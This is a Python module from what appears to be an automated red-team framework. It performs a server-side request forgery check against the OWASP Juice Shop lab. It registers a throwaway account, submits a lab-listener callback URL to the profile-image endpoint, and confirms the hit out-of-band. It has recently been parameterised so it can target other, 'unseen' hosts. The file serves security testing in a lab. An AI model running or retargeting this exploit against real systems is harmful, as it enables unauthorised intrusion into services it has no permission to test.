"""Server-side request forgery on Juice Shop, proven out-of-band (Y-06).

Juice Shop fetches a user-supplied profile-image URL server-side, but only for a logged-in
user. So we register a throwaway lab account, log in, then set the profile image to the lab
listener with a unique token. A hit from the Juice Shop container proves the server made the
request. The callback uses the lab-INTERNAL listener address, because the fetch happens from
inside the target, not from us. Our own `/hits` lookup goes through the host-published port.

Auth is sent both as a Bearer header and as the `token` cookie, because the profile page uses
the cookie while REST routes use the header. `IMAGE_URL_PATH` is Juice Shop's documented SSRF
endpoint; it is exercised by the lab test (`test_web_lab.py`), not asserted here.

Endpoint wiring (2026-12-24, unseen-target follow-up to docs/evidence/red/2026-12-24_unseen-
target-dvwa.md): which endpoint accepts a URL, which POST field carries it, and how auth is
attached are now `path`, `field_name` and `auth_headers` parameters -- the same pattern
`sqli_blind.py`'s `login`/`success_check` and `session.py`'s `auth_headers` already use. The
defaults are still Juice Shop's own profile-image endpoint and Bearer-plus-cookie auth,
unchanged; `login` (how the attempt account itself is created) is unchanged too -- Juice
Shop's self-registration has no equivalent on most unseen targets, so a caller pointing this
at one still needs to supply its own already-authenticated `http`/`bearer`, not just a path.
"""

from collections.abc import Callable

from red.adapters.http import HttpTool
from red.domains.web.juice_auth import LAB_PASSWORD, register_and_login
from red.lab import JUICE_SHOP, OOB_LISTENER, OOB_LISTENER_INTERNAL
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

IMAGE_URL_PATH = "/profile/image/url"
FIELD_NAME = "imageUrl"

# Builds the headers that carry a logged-in account's auth on the submit request.
AuthHeaders = Callable[[str | None], dict[str, str]]


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="SSRF via profile image URL",
        cwe_id="CWE-918",
        stride_category="Information Disclosure",
        mitre_technique_id="T1190",
        target=url,
        severity="high",
    )


def _auth_headers(bearer: str | None) -> dict[str, str]:
    if not bearer:
        return {}
    return {"Authorization": f"Bearer {bearer}", "Cookie": f"token={bearer}"}


def run(
    http: HttpTool, *, base_url: str = JUICE_SHOP, listener: str = OOB_LISTENER,
    listener_internal: str = OOB_LISTENER_INTERNAL, token: str | None = None,
    path: str = IMAGE_URL_PATH, field_name: str = FIELD_NAME, auth_headers: AuthHeaders = _auth_headers,
) -> VerifiedFinding | None:
    """Live attempt. The target must reach `listener_internal`; we read hits via `listener`.

    `path`, `field_name` and `auth_headers`, if given, replace only which endpoint is asked to
    fetch a URL, which field carries it, and how the logged-in account's auth is attached --
    the defaults are Juice Shop's own profile-image endpoint, unchanged. `OobCallbackOracle`
    still does the actual judging, on whatever the submit request and the listener observe.
    """
    token = token or new_token()
    email = f"ssrf-{token}@horusmart.lab"
    bearer = register_and_login(http, base_url, email=email, password=LAB_PASSWORD)

    url = base_url.rstrip("/") + path
    callback = f"{listener_internal.rstrip('/')}/ssrf/{token}"
    http.request("POST", url, data={field_name: callback}, headers=auth_headers(bearer))

    verdict, proof = OobCallbackOracle(
        http, token, listener=listener,
        requests=[
            {"method": "POST", "path": "/rest/user/login", "note": f"login as {email}"},
            {"method": "POST", "path": path, "note": f"{field_name}={callback}"},
        ],
    ).judge()
    return keep(_candidate(url), verdict, proof)
